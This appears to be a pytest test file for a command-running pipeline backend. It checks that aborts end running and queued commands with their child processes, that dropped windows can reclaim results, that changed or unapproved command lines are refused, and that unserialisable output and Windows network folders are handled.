async def _started_tree(db, tmp_path, ws: str) -> tuple[asyncio.Future, int, int]:
    """A running command that started a child of its own: (its run, its pid,
    the child's pid)."""
    pids = tmp_path / "pids"
    command = _py(
        "import os, subprocess, sys, time; "
        "c = subprocess.Popen([sys.executable, '-c', 'import time; time.sleep(60)']); "
        f"open({str(pids)!r}, 'w').write(str(os.getpid()) + ' ' + str(c.pid)); "
        "time.sleep(60)"
    )
    await _approve(command, ws)
    running = asyncio.ensure_future(_run(command, ws))
    deadline = time.monotonic() + 15
    while not (pids.exists() and len(pids.read_text().split()) == 2):
        assert time.monotonic() < deadline, "the command never started"
        assert not running.done(), running.result()
        await asyncio.sleep(0.05)
    parent, child = map(int, pids.read_text().split())
    return running, parent, child


@pytest.mark.asyncio
@pytest.mark.parametrize("ending", ["pipeline.abort", "pipeline.reset"])
async def test_ending_the_run_ends_its_running_commands_and_their_children(store, db, tmp_path, ending) -> None:
    ws = tmp_path / "ws"
    ws.mkdir()
    _going(ws)
    running, parent, child = await _started_tree(db, tmp_path, str(ws))

    await raw(ending, {"workspace_path": str(ws)})

    frame = await asyncio.wait_for(running, timeout=10)
    assert frame["ok"] is False and frame["error"]["code"] == "ABORTED", frame
    assert await _gone(parent), "the command outlived its run"
    assert await _gone(child), "a process the command started outlived its run"


@pytest.mark.asyncio
async def test_ending_one_run_leaves_another_workspaces_commands_alone(store, db, tmp_path) -> None:
    mine, other = tmp_path / "mine", tmp_path / "other"
    mine.mkdir()
    other.mkdir()
    _going(mine)
    running, parent, child = await _started_tree(db, tmp_path, str(other))
    try:
        await raw("pipeline.abort", {"workspace_path": str(mine)})
        await asyncio.sleep(0.3)
        assert not running.done() and _alive(parent) and _alive(child)
    finally:
        pc.abort_running(str(other))
        await asyncio.wait_for(running, timeout=10)


@pytest.mark.asyncio
async def test_an_aborted_run_does_not_start_commands_still_waiting_for_a_slot(store, db, tmp_path, monkeypatch) -> None:
    monkeypatch.setitem(pg.LIMITS, "max_parallel_commands", 1)
    ws = tmp_path / "ws"
    ws.mkdir()
    _going(ws)
    running, parent, _child = await _started_tree(db, tmp_path, str(ws))
    marker = tmp_path / "queued-ran"
    queued_command = _py(f"open({str(marker)!r}, 'w').close()")
    await _approve(queued_command, ws)
    queued = asyncio.ensure_future(_run(queued_command, str(ws)))
    await asyncio.sleep(0.2)
    assert not queued.done()

    await raw("pipeline.abort", {"workspace_path": str(ws)})

    for frame in await asyncio.wait_for(asyncio.gather(running, queued), timeout=10):
        assert frame["ok"] is False and frame["error"]["code"] == "ABORTED", frame
    await asyncio.sleep(0.3)
    assert not marker.exists()
    assert await _gone(parent)


@pytest.mark.asyncio
async def test_an_abort_before_the_command_started_is_not_missed(store, db, tmp_path) -> None:
    # It lands while the approval is still being read.
    marker = tmp_path / "ran"
    command = _py(f"import time; time.sleep(0.5); open({str(marker)!r}, 'w').close()")
    await _approve(command, tmp_path)
    asked = asyncio.ensure_future(_run(command, tmp_path))
    await asyncio.sleep(0)
    assert pc.abort_running(str(tmp_path)) == 1
    frame = await asyncio.wait_for(asked, timeout=10)
    assert frame["ok"] is False and frame["error"]["code"] == "ABORTED", frame
    assert not marker.exists()


@pytest.mark.asyncio
async def test_a_command_asked_for_after_its_run_ended_does_not_start(store, db, tmp_path) -> None:
    marker = tmp_path / "ran"
    command = _py(f"open({str(marker)!r}, 'w').close()")
    await _approve(command, tmp_path)
    _going(tmp_path)
    await raw("pipeline.abort", {"workspace_path": str(tmp_path)})
    frame = await raw("pipeline.command.run", {"command": command, "workspace_path": str(tmp_path)})
    assert frame["ok"] is False and frame["error"]["code"] == "ABORTED", frame
    assert not marker.exists()


@pytest.mark.asyncio
async def test_abort_finds_the_commands_however_the_workspace_is_spelled(store, db, tmp_path) -> None:
    ws = tmp_path / "ws"
    ws.mkdir()
    running, parent, child = await _started_tree(db, tmp_path, str(ws) + "/")
    try:
        await raw("pipeline.abort", {"workspace_path": str(ws)})
        frame = await asyncio.wait_for(asyncio.shield(running), timeout=5)
        assert frame["error"]["code"] == "ABORTED"
        assert await _gone(parent) and await _gone(child)
    finally:
        pc.abort_running(str(ws) + "/")
        await running


@pytest.mark.asyncio
@pytest.mark.parametrize("ending", ["pipeline.abort", "pipeline.reset"])
@pytest.mark.parametrize("ran_through_the_link", [True, False])
async def test_ending_the_run_finds_its_commands_through_a_link(store, db, tmp_path, ending, ran_through_the_link) -> None:
    real, link = tmp_path / "real", tmp_path / "link"
    real.mkdir()
    link.symlink_to(real)
    ran_as, ended_as = (link, real) if ran_through_the_link else (real, link)
    running, parent, child = await _started_tree(db, tmp_path, str(ran_as))
    try:
        await raw(ending, {"workspace_path": str(ended_as)})
        frame = await asyncio.wait_for(asyncio.shield(running), timeout=5)
        assert frame["error"]["code"] == "ABORTED"
        assert await _gone(parent) and await _gone(child)
    finally:
        pc.abort_running(str(ran_as))
        await running


def test_windows_finds_a_run_whatever_the_case_of_its_path(monkeypatch) -> None:
    import ntpath

    for name in ("abspath", "realpath", "normcase"):
        monkeypatch.setattr(os.path, name, getattr(ntpath, name))
    assert pc._run_keys("C:\\Work\\Shop") & pc._run_keys("c:/work/shop/")


@pytest.mark.asyncio
async def test_cancel_ends_what_runs_and_what_waits_for_a_slot(store, db, tmp_path, monkeypatch) -> None:
    # What an abort sends first, ahead of the node states it has to store.
    monkeypatch.setitem(pg.LIMITS, "max_parallel_commands", 1)
    ws = tmp_path / "ws"
    ws.mkdir()
    running, parent, _child = await _started_tree(db, tmp_path, str(ws))
    marker = tmp_path / "queued-ran"
    queued_command = _py(f"open({str(marker)!r}, 'w').close()")
    await _approve(queued_command, ws)
    queued = asyncio.ensure_future(_run(queued_command, str(ws)))
    await asyncio.sleep(0.2)
    try:
        frame = await raw("pipeline.command.cancel", {"workspace_path": str(ws)})
        assert frame["ok"] is True and frame["payload"]["ended"] == 2, frame
        for ended in await asyncio.wait_for(asyncio.gather(running, queued), timeout=10):
            assert ended["error"]["code"] == "ABORTED", ended
    finally:
        pc.abort_running(str(ws))
    assert await _gone(parent)
    assert not marker.exists()


@pytest.mark.asyncio
@pytest.mark.parametrize("ending", ["pipeline.abort", "pipeline.reset"])
async def test_ending_the_run_ends_its_commands_before_it_is_stored(store, db, tmp_path, monkeypatch, ending) -> None:
    _going(tmp_path)
    running, parent, _child = await _started_tree(db, tmp_path, str(tmp_path))
    cancelled_at_the_write: list[bool] = []
    name = ending.replace("pipeline.", "") + "_pipeline"
    write, abort_running = getattr(store, name), pc.abort_running
    ended: list[int] = []

    def note_write(*args: Any, **kwargs: Any) -> Any:
        cancelled_at_the_write.append(sum(ended) == 1)
        return write(*args, **kwargs)

    monkeypatch.setattr(store, name, note_write)
    monkeypatch.setattr(pc, "abort_running", lambda ws: ended.append(abort_running(ws)))
    await raw(ending, {"workspace_path": str(tmp_path)})
    await asyncio.wait_for(running, timeout=10)
    assert cancelled_at_the_write == [True]
    assert await _gone(parent)


@pytest.mark.asyncio
async def test_ending_a_run_again_does_not_cut_short_the_first_clean_up(store, db, tmp_path, monkeypatch) -> None:
    # An abort says it three times: the cancel ahead of it, before and after
    # its own write. The kill of the first one must not be cancelled by the next.
    cleaned: list[int] = []
    kill = pc._kill_tree_and_reap

    async def slow_kill(process: Any, job: Any) -> None:
        await asyncio.sleep(0.2)
        await kill(process, job)
        cleaned.append(process.pid)

    monkeypatch.setattr(pc, "_kill_tree_and_reap", slow_kill)
    running, parent, child = await _started_tree(db, tmp_path, str(tmp_path))
    await raw("pipeline.command.cancel", {"workspace_path": str(tmp_path)})
    await asyncio.sleep(0.05)
    await raw("pipeline.abort", {"workspace_path": str(tmp_path)})
    await asyncio.wait_for(running, timeout=10)
    assert cleaned == [parent]
    assert await _gone(parent) and await _gone(child)


# ── An abort while a command starts ─────────────────────────────────────────

def _pids_of(tag: str) -> list[int]:
    """The processes this test started: those whose command line has ``tag``."""
    import subprocess

    out = subprocess.run(["pgrep", "-f", tag], capture_output=True, text=True, check=False).stdout
    return [int(p) for p in out.split()]


def _end(pids: list[int]) -> None:
    for pid in pids:
        try:
            os.kill(pid, 9)
        except OSError:
            pass


@pytest.mark.skipif(sys.platform == "win32", reason="pgrep")
@pytest.mark.asyncio
async def test_an_abort_while_commands_start_leaves_none_running(store, db, tmp_path, monkeypatch) -> None:
    monkeypatch.setitem(pg.LIMITS, "max_parallel_commands", None)
    tag = f"sleep 97{os.getpid()}"
    left: dict[float, int] = {}
    try:
        for delay in (0.05, 0.1, 0.15, 0.2, 0.3):
            commands = [f"{tag} # {delay}-{i}" for i in range(20)]
            for command in commands:
                await _approve(command, tmp_path)
            _going(tmp_path)
            asked = [asyncio.ensure_future(_run(c, tmp_path, node_id=f"n{i}")) for i, c in enumerate(commands)]
            await asyncio.sleep(delay)
            await raw("pipeline.abort", {"workspace_path": str(tmp_path)})
            for frame in await asyncio.wait_for(asyncio.gather(*asked), timeout=30):
                assert frame["ok"] is False, frame
            await asyncio.sleep(0.3)
            left[delay] = len(_pids_of(tag))
            _end(_pids_of(tag))
    finally:
        _end(_pids_of(tag))
    assert not any(left.values()), left


@pytest.mark.skipif(sys.platform == "win32", reason="POSIX shell and process groups")
@pytest.mark.asyncio
@pytest.mark.parametrize("at", ["spawn", "note"])
async def test_a_command_aborted_before_it_is_on_record_is_ended(tmp_path, monkeypatch, at) -> None:
    # The process is there, and run() has not come to wait for it yet.
    monkeypatch.setattr(pc, "groups_file", lambda: tmp_path / "groups.json")
    started = asyncio.Event()
    spawned: list[int] = []
    spawn, note = pc._spawn, pc._note_group

    async def slow_spawn(command: str, folder: str) -> Any:
        process = await spawn(command, folder)
        spawned.append(process.pid)
        if at == "spawn":
            started.set()
            await asyncio.sleep(0.2)
        return process

    loop = asyncio.get_running_loop()

    def slow_note(*args: Any) -> None:
        if at == "note" and not started.is_set():
            loop.call_soon_threadsafe(started.set)
            time.sleep(0.2)
        note(*args)

    monkeypatch.setattr(pc, "_spawn", slow_spawn)
    monkeypatch.setattr(pc, "_note_group", slow_note)
    running = asyncio.ensure_future(pc.run("sleep 30 & sleep 30; true", str(tmp_path), 60))
    await started.wait()
    running.cancel()
    await asyncio.sleep(0.05)
    running.cancel()  # a second one does not cut the clean-up short
    with pytest.raises(asyncio.CancelledError):
        await asyncio.wait_for(running, timeout=10)
    try:
        assert await _gone(spawned[0], 1.0), "the command outlived its abort"
        # (EPERM is macOS' answer for a group of which only zombies are left.)
        with pytest.raises((ProcessLookupError, PermissionError)):
            os.killpg(spawned[0], 0)
        assert pc._groups() == []
    finally:
        try:
            os.killpg(spawned[0], 9)
        except (ProcessLookupError, PermissionError):
            pass


# ── A window that goes away ─────────────────────────────────────────────────

async def _asked_and_left(command: str, ws: Any, node_id: str = "qc") -> None:
    """Ask for ``command`` as node ``node_id`` and go away (the window's
    connection dropped) once it is running."""
    _going(ws)
    asked = asyncio.ensure_future(raw("pipeline.command.run", {"command": command, "workspace_path": str(ws), "node_id": node_id}))
    await asyncio.sleep(0.4)
    assert not asked.done()
    asked.cancel()
    await asyncio.gather(asked, return_exceptions=True)


def _claim(ws: Any, node_id: str = "qc", command: str = "") -> Any:
    return raw("pipeline.command.run", {"command": command, "workspace_path": str(ws), "node_id": node_id, "claim": True})


@pytest.mark.asyncio
async def test_a_command_goes_on_when_its_window_goes_away_and_the_window_takes_its_result_back(db, tmp_path) -> None:
    marker = tmp_path / "done"
    command = _py(f"import time; open({str(marker)!r}, 'a').write('+'); time.sleep(1); print('finished')")
    await _approve(command, tmp_path)
    await _asked_and_left(command, tmp_path)
    frame = await asyncio.wait_for(_claim(tmp_path, command=command), timeout=10)
    assert frame["ok"] is True and frame["payload"]["exit_code"] == 0, frame
    assert frame["payload"]["stdout"].strip() == "finished"
    assert marker.read_text() == "+", "the command ran again instead of being taken back"


@pytest.mark.asyncio
async def test_a_result_that_came_while_no_window_was_there_is_kept_for_one_claim(db, tmp_path) -> None:
    command = _py("import time; time.sleep(0.6); print('kept')")
    await _approve(command, tmp_path)
    await _asked_and_left(command, tmp_path)
    await asyncio.sleep(1.5)
    frame = await _claim(tmp_path, command=command)
    assert frame["ok"] is True and frame["payload"]["stdout"].strip() == "kept", frame
    again = await _claim(tmp_path, command=command)
    assert again["ok"] is False and again["error"]["code"] == "NOT_RUNNING", again


@pytest.mark.asyncio
@pytest.mark.parametrize("asked_by", ["run", "claim"])
async def test_a_result_whose_answer_did_not_get_out_is_still_there(db, tmp_path, monkeypatch, asked_by) -> None:
    # The connection drops while the answer is being sent: the window comes
    # back for it, and it is not gone with the answer.
    command = "sleep 0.5; echo kept"
    await _approve(command, tmp_path)
    _going(tmp_path)
    if asked_by == "claim":
        await _asked_and_left(command, tmp_path)
    session = app.Session(FakeWebSocket())  # type: ignore[arg-type]

    async def drops(data: dict[str, Any]) -> None:
        session.dead = True  # what Session.send_json does when a send fails

    monkeypatch.setattr(session, "send_json", drops)
    await app.handle_message(session, {"id": "r", "type": "pipeline.command.run", "payload": {
        "command": command, "workspace_path": str(tmp_path), "node_id": "qc", "claim": asked_by == "claim"}})
    frame = await _claim(tmp_path, command=command)
    assert frame["ok"] is True and frame["payload"]["stdout"] == "kept\n", frame
    again = await _claim(tmp_path, command=command)
    assert again["ok"] is False and again["error"]["code"] == "NOT_RUNNING", again


@pytest.mark.asyncio
async def test_a_claim_for_a_command_this_backend_never_ran_says_so(db, tmp_path) -> None:
    # The backend restarted meanwhile: what happened to it is not known here.
    _going(tmp_path)
    frame = await _claim(tmp_path, command="ls")
    assert frame["ok"] is False and frame["error"]["code"] == "NOT_RUNNING", frame


@pytest.mark.asyncio
async def test_abort_still_ends_a_command_whose_window_went_away(db, tmp_path) -> None:
    pid_file = tmp_path / "pid"
    command = _py(f"import os, time; open({str(pid_file)!r}, 'w').write(str(os.getpid())); time.sleep(30)")
    await _approve(command, tmp_path)
    await _asked_and_left(command, tmp_path)
    await raw("pipeline.abort", {"workspace_path": str(tmp_path)})
    assert await _gone(int(pid_file.read_text()))
    frame = await _claim(tmp_path, command=command)
    assert frame["ok"] is False and frame["error"]["code"] in ("ABORTED", "NOT_RUNNING"), frame


# ── A result belongs to the line that made it ───────────────────────────────

@pytest.mark.asyncio
@pytest.mark.parametrize("still_running", [False, True])
async def test_a_changed_command_runs_instead_of_taking_the_old_result(db, tmp_path, still_running) -> None:
    old = f"echo $$ > {tmp_path / 'pid'}; sleep {20 if still_running else 0.6}; echo OLD"
    await _approve(old, tmp_path)
    await _approve("echo NEW", tmp_path)
    await _asked_and_left(old, tmp_path)
    if not still_running:
        await asyncio.sleep(1.0)
    frame = await asyncio.wait_for(_run("echo NEW", tmp_path, node_id="qc"), timeout=10)
    assert frame["ok"] is True and frame["payload"]["stdout"] == "NEW\n", frame
    # The node runs one command at a time: the old one is gone by then.
    assert not _alive(int((tmp_path / "pid").read_text()))


@pytest.mark.asyncio
@pytest.mark.parametrize("still_running", [False, True])
async def test_an_unapproved_line_never_gets_the_result_of_an_approved_one(db, tmp_path, still_running) -> None:
    old = f"sleep {2 if still_running else 0.6}; echo OLD"
    await _approve(old, tmp_path)
    await _asked_and_left(old, tmp_path)
    if not still_running:
        await asyncio.sleep(1.0)
    frame = await _run("echo never-approved", tmp_path, node_id="qc")
    assert frame["ok"] is False and frame["error"]["code"] == "NOT_APPROVED", frame


@pytest.mark.asyncio
async def test_a_new_request_for_the_same_line_runs_it_again(db, tmp_path) -> None:
    # Only a claim takes a result that is there: a Resume asks for a new one.
    count = tmp_path / "count"
    command = f"echo x >> {count}; sleep 0.6"
    await _approve(command, tmp_path)
    await _asked_and_left(command, tmp_path)
    await asyncio.sleep(1.0)
    assert (await _run(command, tmp_path, node_id="qc"))["ok"] is True
    assert count.read_text() == "x\nx\n"


@pytest.mark.asyncio
async def test_a_new_request_joins_the_same_line_while_it_still_runs(db, tmp_path) -> None:
    count = tmp_path / "count"
    command = f"echo x >> {count}; sleep 1.5; echo joined"
    await _approve(command, tmp_path)
    await _asked_and_left(command, tmp_path)
    frame = await _run(command, tmp_path, node_id="qc")
    assert frame["ok"] is True and frame["payload"]["stdout"] == "joined\n", frame
    assert count.read_text() == "x\n"


@pytest.mark.asyncio
async def test_a_script_changed_while_it_runs_is_not_joined(db, tmp_path) -> None:
    script = tmp_path / "qc.sh"
    script.write_text("sleep 5; echo OLD\n")
    await _approve("sh qc.sh", tmp_path)
    await _asked_and_left("sh qc.sh", tmp_path)
    # Replaced, not written into: sh reads a running script as it goes.
    (tmp_path / "new").write_text("echo NEW\n")
    os.replace(tmp_path / "new", script)
    frame = await _run("sh qc.sh", tmp_path, node_id="qc")
    assert frame["ok"] is False and frame["error"]["code"] == "NOT_APPROVED", frame


@pytest.mark.asyncio
@pytest.mark.parametrize("done", [False, True])
async def test_a_claim_for_another_line_is_not_given_the_result(db, tmp_path, done) -> None:
    command = "sleep 0.8; echo OLD"
    await _approve(command, tmp_path)
    await _asked_and_left(command, tmp_path)
    if done:
        await asyncio.sleep(1.0)
    frame = await _claim(tmp_path, command="echo NEW")
    assert frame["ok"] is False and frame["error"]["code"] == "NOT_RUNNING", frame
    other = tmp_path / "other"
    other.mkdir()
    frame = await raw("pipeline.command.run", {"command": command, "cwd": str(other), "workspace_path": str(tmp_path),
                                               "node_id": "qc", "claim": True})
    assert frame["ok"] is False and frame["error"]["code"] == "NOT_RUNNING", frame
    # It is still there for the one it belongs to.
    assert (await _claim(tmp_path, command=command))["payload"]["stdout"] == "OLD\n"


@pytest.mark.asyncio
@pytest.mark.parametrize("finished", [False, True])
async def test_a_resume_after_an_abort_while_the_window_was_away_runs_the_command(db, tmp_path, finished) -> None:
    count = tmp_path / "count"
    command = f"echo x >> {count}; sleep 0.8; echo ran"
    await _approve(command, tmp_path)
    await _asked_and_left(command, tmp_path)
    if finished:
        await asyncio.sleep(1.2)
    await raw("pipeline.abort", {"workspace_path": str(tmp_path)})
    await asyncio.sleep(0.5)
    assert not pc._outcomes and not pc._jobs, "an aborted command left a result"
    project = app.project_store.peek(str(tmp_path))
    project.state = "running"
    app.project_store.save(project)
    frame = await raw("pipeline.command.run", {"command": command, "workspace_path": str(tmp_path), "node_id": "qc"})
    assert frame["ok"] is True and frame["payload"]["stdout"] == "ran\n", frame
    assert count.read_text() == "x\nx\n"


# ── A new run in the same workspace ─────────────────────────────────────────

async def _start(ws: Any, task: str, **extra: Any) -> dict[str, Any]:
    frame = await raw("pipeline.start", {"workspace_path": str(ws), "task_description": task, "total_stages": 0,
                                         "stage_blueprint": [], "pipeline_id": "qc", **extra})
    assert frame["ok"], frame
    return frame


def _set_state(ws: Any, state: str) -> None:
    project = app.project_store.peek(str(ws))
    project.state = state
    app.project_store.save(project)


@pytest.fixture
def starts(monkeypatch):
    """What pipeline.start touches beside the run itself."""
    async def quiet(*_a: Any, **_k: Any) -> None:
        pass

    monkeypatch.setattr(app, "tokens_store", SimpleNamespace(start_run=lambda *a, **k: None, end_run=lambda *a, **k: None))
    monkeypatch.setattr(app, "_register_workspace_and_backfill", lambda *_a: None)
    monkeypatch.setattr(app, "broadcast_tokens_changed", quiet)


@pytest.mark.asyncio
@pytest.mark.parametrize("finished", [False, True])
async def test_a_new_run_ends_what_the_last_one_still_held(db, tmp_path, starts, finished) -> None:
    pid = tmp_path / "pid"
    command = f"echo $$ > {pid}; sleep {0.6 if finished else 30}; echo old"
    await _approve(command, tmp_path)
    await _start(tmp_path, "same task")
    await _asked_and_left(command, tmp_path)
    if finished:
        await asyncio.sleep(1.0)
        assert pc._outcomes
    # The window of that run is gone for good, and another starts one: in the
    # same second with the same task, its run id is the old one's too.
    _set_state(tmp_path, "idle")
    await _start(tmp_path, "same task")
    assert not pc._jobs and not pc._outcomes
    assert await _gone(int(pid.read_text())), "the last run's command went on beside the new run"


@pytest.mark.asyncio
async def test_a_script_changed_while_its_command_waited_for_a_slot_is_not_run(db, tmp_path, monkeypatch) -> None:
    monkeypatch.setitem(pg.LIMITS, "max_parallel_commands", 1)
    marker = tmp_path / "ran"
    (tmp_path / "qc.sh").write_text("echo reviewed\n")
    await _approve("sleep 1.5", tmp_path)
    await _approve("sh qc.sh", tmp_path)
    first = asyncio.ensure_future(_run("sleep 1.5", tmp_path))
    await asyncio.sleep(0.4)
    waiting = asyncio.ensure_future(_run("sh qc.sh", tmp_path))
    await asyncio.sleep(0.4)
    assert not waiting.done()
    (tmp_path / "qc.sh").write_text(f"touch {marker}\n")
    frame = await asyncio.wait_for(waiting, timeout=10)
    assert frame["ok"] is False and frame["error"]["code"] == "NOT_APPROVED", frame
    assert not marker.exists()
    await first


@pytest.mark.asyncio
async def test_a_command_the_last_run_left_waiting_does_not_start_in_the_new_one(db, tmp_path, starts, monkeypatch) -> None:
    monkeypatch.setitem(pg.LIMITS, "max_parallel_commands", 1)
    marker = tmp_path / "ran"
    await _approve("sleep 2", tmp_path)
    await _approve(f"touch {marker}", tmp_path)
    await _start(tmp_path, "first")
    first = asyncio.ensure_future(_run("sleep 2", tmp_path))  # no node: not held
    await asyncio.sleep(0.4)
    waiting = asyncio.ensure_future(_run(f"touch {marker}", tmp_path))
    await asyncio.sleep(0.4)
    _set_state(tmp_path, "idle")
    await _start(tmp_path, "second")
    frame = await asyncio.wait_for(waiting, timeout=10)
    assert frame["ok"] is False and frame["error"]["code"] == "ABORTED", frame
    assert not marker.exists()
    await first


@pytest.mark.asyncio
async def test_starting_a_child_run_leaves_its_parents_commands_going(db, tmp_path, starts) -> None:
    command = "sleep 1.2; echo parent"
    await _approve(command, tmp_path)
    await _start(tmp_path, "parent")
    await _asked_and_left(command, tmp_path)
    project = app.project_store.peek(str(tmp_path))
    held = dict(pc._jobs)
    project.run_stack = [{"id": "f1", "pipeline_name": "qc", "run": {
        "log_file_name": project.log_file_name, "pipeline_id": project.pipeline_id}}]
    project.state = "suspended"
    app.project_store.save(project)
    await _start(tmp_path, "child", child_of="f1")
    assert held and pc._jobs == held
    await asyncio.sleep(1.2)
    (done,) = pc._outcomes.values()
    assert done.task.result()["stdout"] == "parent\n"


# ── The run as every window sees it once it ended ───────────────────────────

@pytest.mark.asyncio
@pytest.mark.parametrize(("ending", "state"), [
    ("pipeline.complete", "completed"), ("pipeline.abort", "aborted"), ("pipeline.reset", "idle"),
])
async def test_ending_a_run_broadcasts_its_stored_state(store, db, tmp_path, monkeypatch, ending, state) -> None:
    sent: list[dict[str, Any]] = []

    async def broadcast(event: dict[str, Any], **_kw: Any) -> None:
        sent.append(event)

    monkeypatch.setattr(app, "broadcast", broadcast)
    store.start_pipeline(str(tmp_path), task_description="qc", total_stages=0, stage_blueprint=[], pipeline_id="p")
    store.record_node_states(str(tmp_path), nodes={
        "a": {"status": "done"}, "b": {"status": "failed", "error": "exit 1"},
        "c": {"status": "done" if state == "completed" else "running"},
    })
    await raw(ending, {"workspace_path": str(tmp_path)})
    last = [e["payload"] for e in sent if e["type"] == "pipeline.node_states_changed"][-1]
    stored = store.peek(str(tmp_path))
    assert last["state"] == stored.state == state
    assert last["pipeline_id"] == "p" and last["run_id"] == stored.log_file_name != ""
    assert last["nodes"] == stored.node_states
    assert {n: s["status"] for n, s in last["nodes"].items()} == {
        "a": "done", "b": "failed", "c": "done" if state == "completed" else "aborted",
    }


@pytest.mark.asyncio
async def test_resetting_a_workspace_without_a_run_broadcasts_nothing(store, db, tmp_path, monkeypatch) -> None:
    sent: list[dict[str, Any]] = []

    async def broadcast(event: dict[str, Any], **_kw: Any) -> None:
        sent.append(event)

    monkeypatch.setattr(app, "broadcast", broadcast)
    frame = await raw("pipeline.reset", {"workspace_path": str(tmp_path / "none")})
    assert frame["ok"] is True
    assert [e for e in sent if e["type"] == "pipeline.node_states_changed"] == []


# ── Output no JSON can carry ────────────────────────────────────────────────

@pytest.mark.parametrize("value", [
    "NaN", "Infinity", "-Infinity", '{"score": NaN}', "1e400", "[1, -1e400]", '"\\ud800"', "[" * 200_000,
])
def test_an_output_json_cannot_carry_is_an_output_error(value: str) -> None:
    got, error = pc.output_block(f"---OUTPUT-START---\n{value}\n---OUTPUT-END---")
    assert got is None and error


@pytest.mark.asyncio
async def test_a_request_whose_command_prints_nan_is_answered(db, tmp_path) -> None:
    command = _py("print('---OUTPUT-START---'); print('{\"score\": NaN}'); print('---OUTPUT-END---')")
    await _approve(command, tmp_path)
    frame = await asyncio.wait_for(_run(command, tmp_path), timeout=20)
    assert frame["ok"] is True and frame["payload"]["exit_code"] == 0, frame
    assert frame["payload"]["output"] is None and "NaN" in frame["payload"]["output_error"]
    json.dumps(frame, allow_nan=False).encode("utf-8")


# ── Windows ─────────────────────────────────────────────────────────────────

@pytest.mark.parametrize(("cwd", "workspace"), [
    ("\\\\host\\share", "C:\\work"), ("", "\\\\host\\share\\work"), ("//host/share", "C:\\work"),
    ("Z:\\work", "C:\\work"),  # a mapped drive: the resolved path is the share
])
def test_windows_refuses_a_network_folder(monkeypatch, cwd: str, workspace: str) -> None:
    # cmd.exe cannot start in one: it goes to the Windows folder instead.
    import ntpath

    monkeypatch.setattr(pc.osplat, "platform_id", "win32")
    monkeypatch.setattr(os.path, "isabs", ntpath.isabs)
    monkeypatch.setattr(os.path, "isdir", lambda p: True)
    monkeypatch.setattr(os.path, "realpath", lambda p: "\\\\nas\\work" if p.startswith("Z:") else ntpath.normpath(p))
    with pytest.raises(pc.Refused) as refused:
        pc.run_folder(cwd, workspace)
    assert refused.value.code == "BAD_REQUEST" and "network" in str(refused.value)
    assert pc.run_folder("C:\\work", workspace) == "C:\\work"
